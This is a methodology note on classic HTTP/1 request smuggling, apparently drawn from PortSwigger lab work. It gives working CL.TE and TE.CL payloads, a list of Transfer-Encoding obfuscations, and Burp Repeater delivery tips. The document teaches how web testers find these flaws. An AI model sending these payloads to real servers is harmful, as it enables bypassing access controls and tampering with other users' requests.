# Classic HTTP/1 desyncs: CL.TE, TE.CL, TE.TE

HTTP/1 delimits a request body two ways: `Content-Length` (CL, byte count) and
`Transfer-Encoding: chunked` (TE, chunks ending with a `0`-size chunk). The spec says ignore CL when both
are present, but chained servers disagree. Notation X.Y = front-end uses X, back-end uses Y.

## CL.TE (front-end: Content-Length, back-end: Transfer-Encoding)
```
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```
Front-end (CL:13) forwards the whole thing. Back-end (TE) reads the `0` chunk as the terminator, so
`SMUGGLED` is left as the start of the NEXT request. (PortSwigger basic CL.TE lab.)

## TE.CL (front-end: Transfer-Encoding, back-end: Content-Length)
```
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0

```
Front-end (TE) reads the 8-byte chunk then the `0` terminator. Back-end (CL:3) reads only 3 bytes (up to
just after `8`), leaving `SMUGGLED` as the next request. In Burp Repeater: turn OFF "Update Content-
Length", and include the trailing `\r\n\r\n` after the final `0`. (Basic TE.CL lab.)

## TE.TE (both support TE; obfuscate so one ignores it)
Both servers understand TE, but one can be induced to IGNORE an obfuscated Transfer-Encoding header; then
it degrades to CL.TE or TE.CL. Find an obfuscation only one side honors:
```
Transfer-Encoding: xchunked
Transfer-Encoding : chunked          (space before the colon)
Transfer-Encoding: chunked
Transfer-Encoding: x                  (duplicate headers)
Transfer-Encoding:[tab]chunked
[space]Transfer-Encoding: chunked     (leading space)
X: X[\n]Transfer-Encoding: chunked    (header folded into another)
Transfer-Encoding
 : chunked                            (newline before the colon)
```
Whichever side ignores the obfuscated TE uses the other length mechanism, producing the disagreement.
(Obfuscating-the-TE-header lab.)

## Byte-accuracy matters
- The `Content-Length` and chunk sizes must be exact; an off-by-one breaks the desync or times out.
- Chunk sizes are HEX. Chunked bodies end with a `0`-size chunk then `\r\n\r\n`.
- Line endings must be real CRLF where the protocol requires; tools that auto-rewrite headers (and
  auto-set Content-Length) will break these payloads - this is why Burp Repeater with "Update Content-
  Length" off (or Turbo Intruder) is required, and plain browsers/fetch cannot do it.

## From disagreement to attack
Once you know the class, the smuggled prefix is a second request (e.g. `GET /admin ...`) that the back-end
treats as the start of the next request. The impact comes from what that prefix does to the NEXT user's
request on the connection (see `impacts-and-reporting.md`). Always detect with timing and confirm on one
connection first (see `detection-and-confirmation.md`).
